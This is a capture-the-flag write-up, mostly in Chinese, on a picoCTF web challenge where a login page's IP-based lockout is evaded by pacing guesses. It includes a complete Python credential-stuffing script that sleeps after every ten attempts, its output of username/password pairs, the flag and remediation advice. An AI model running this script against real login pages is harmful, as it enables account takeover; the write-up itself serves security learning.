# Fool the Lockout

| Field | Value |
|---|---|
| **CTF / Event** | picoCTF 2026 |
| **Category** |  Web Exploitation|
| **Difficulty** | Medium |
| **Date Solved** | 2026-12-07 |
| **Tools Used** | python |

---

## 1. Challenge Description

Your friend is building a simple website with a login page.

To stop brute forcing and credential stuffing, they’ve added an IP-based rate limit: exceed the attempt threshold and your IP is blocked for a while. They’re convinced this makes guessing credentials impossible.

To test their defense, they’ve:

Created a dummy account with a random username–password pair from public credential lists.
Given you those username and password lists.
Shared the full source code.
Can you bypass the rate limit, log in, and capture the flag?

---

## 2. Recon

題目提供了 app.py 和登入頁面以及一份帳號密碼字典 creds-dump.txt。目標是從字典中找出有效的登入憑證。

但網站設有登入次數限制及鎖定機制，因此無法直接連續提交所有帳號密碼。

## 3. Analysis

首先根據題目敘述，網站會依據 IP 計算登入錯誤次數與請求頻率。我先在 Burp Suite Intruder 中嘗試透過偽造 `X-Forwarded-For` 標頭來繞過來源 IP 限制，但測試後發現無效，因此決定直接檢視題目提供的 `app.py` 原始碼。

在原始碼中發現後端直接使用：
```python
client_ip = request.remote_addr
```
直接抓去 client 的 IP ，並不是讀取 Header 中的資訊。

後來看到以下關鍵程式碼
```python
MAX_REQUESTS = 10      # max failed attempts before a user is locked out
EPOCH_DURATION = 30     # timeframe for failed attempts (in seconds)
LOCKOUT_DURATION = 120      # duration a user will be locked out for (in seconds)
```

發現只要30秒內嘗試不超過10次就不會被鎖定120秒，所以我們可以寫一個python腳本繞過以上規則來自動攻擊。

---

## 4. Exploitation
攻擊腳本執行邏輯如下：
 1. read account and password
 2. Send POST request
 3. check respone if it's right
 4. if tried times till 9 then break for 30s
 5. new round

### 4.1 read account and password
```python
# 1. read account and password
with open("CTF/creds-dump.txt", "r") as f:
    creds = f.readlines()
    for i in range(len(creds)):
        
        acc,pwd=creds[i].split(";")  
        pwd=pwd.replace("\n","")
```



### 4.2 Send POST request
```python
# 2. Send POST request
data={
    "username":acc,
    "password":pwd
}
response=requests.post(url,data=data)
```

### 4.3 check respone if it's right
透過觀察一般登入失敗的頁面長度固定為 928 bytes，因此以回傳長度變化作為判斷登入成功的依據。

```python
# 3. check respone if it's right
if(len(response.text)!=928):
    print(f"{acc} {pwd} success")
    break
print(f"{acc} {pwd} {len(response.text)} faild")
```

### 4.4 check tried times
```python
# 4. check counter
counter+=1
if(counter==10): 
    time.sleep(31)
    counter=0
```

### 4.5 final code

```python
import requests
import time

# 1. read acc and password
# 2. Send POST request
# 3. check respone if it's right
# 4. if tries time until 9 times then break for 30s
# 5. new round

url="http://xebec.cylabacademy.net:20786/login"
counter=0

with open("CTF/creds-dump.txt", "r") as f:
    
    creds = f.readlines()
    for i in range(len(creds)):
     
        # 1. read acc and password
        acc,pwd=creds[i].split(";")  
        pwd=pwd.replace("\n","")
        
        # 2. Send POST request
        data={
            "username":acc,
            "password":pwd
        }
        response=requests.post(url,data=data)

        # 3. check respone if it's right
        if(len(response.text)!=928):
            print(f"{acc} {pwd} success")
            break
        print(f"{acc} {pwd} {len(response.text)} faild")
        
        # 4. check counter
        counter+=1
        if(counter==10): 
            time.sleep(31)
            counter=0
```

Output:

<details>
<summary>展開腳本執行結果</summary>

```bash
rora winner1 928 faild
birendra rumble 928 faild
khalid sting 928 faild
stanislaw ming 928 faild
maged nimrod 928 faild
sigrid telephon 928 faild
alysse sutton 928 faild
emely tyrant 928 faild
cornel rodman 928 faild
shamira marion 928 faild
cymbre california 928 faild
romola steven 928 faild
leisa basketba 928 faild
goldie ferrari 928 faild
celia beatles 928 faild
kathrine tango 928 faild
adrianne iiiiii 928 faild
rebbecca core 928 faild
meridel bolton 928 faild
riva trent 928 faild
dorris sponge 928 faild
ngai ellie 928 faild
gwynn grizzly 928 faild
olenka london1 928 faild
vahe devilman 928 faild
germ bigguns 928 faild
bradwin doogie 928 faild
marinette pic\'s 928 faild
kori swimming 928 faild
leita 4you 928 faild
arzu calimero 928 faild
roanna trooper1 928 faild
meena tracy 928 faild
beryle zippy 928 faild
field sunflowe 928 faild
keaton hall 928 faild
amandine whatup 928 faild
cherise dean 928 faild
aidan gallaries 928 faild
medria locutus 928 faild
marga infinite 928 faild
triston kristina 928 faild
ljilyana carsten 928 faild
paulo chicks 928 faild
woodrow 14141414 928 faild
dacie diamond1 928 faild
evy sex4me 928 faild
amabelle fatty 928 faild
technical market 928 faild
celesta drive 928 faild
sherill icecube 928 faild
nadir vides 928 faild
ayesha necklace 928 faild
dolorita concorde 928 faild
linnet yaya 928 faild
clareta yankee1 928 faild
colm goblue 928 faild
felton divine 928 faild
tera mccabe 928 faild
bethan barber 928 faild
rohit berry 928 faild
cali assword 928 faild
faina choke 928 faild
saleem ella 928 faild
luelle bolitas 928 faild
emmey spanner 928 faild
carlyn kokoko 928 faild
sallyanne mordor 928 faild
my hotsex 928 faild
constantia budlight 928 faild
tenille lambert success
```
</details>


### 4.6 Flag Retrieval
最後登入帳號之後，就可以看到flag了。

---

## 5. Flag

```
academy{f00l_7h4t_l1m1t3r_183a66ba}
```

---

## 6. Lessons Learned
 
- 學習使用 Python Requests 套件

- 了解 X-Forwarded-For 與實際客戶端 IP 的差異，以及後端取得來源 IP 的方式。

- 了解 Rate Limiting 與 Lockout 的運作原理，以及登入限制機制可能存在的設計缺陷。

- 了解閱讀網站原始碼的重要性，相較於盲目嘗試攻擊方法，分析程式邏輯能更有效地找出問題。


## 7. Remediation  
他的防禦機制缺點在於試錯的成本太小了，只要30秒就可以重置次數，而且重製之後沒有累計處罰，導致可以在短時間內多次嘗試而破解。

### 補救措施:
- 增加單一 IP 的跨輪檢測
- 增加驗證碼，增加破解難度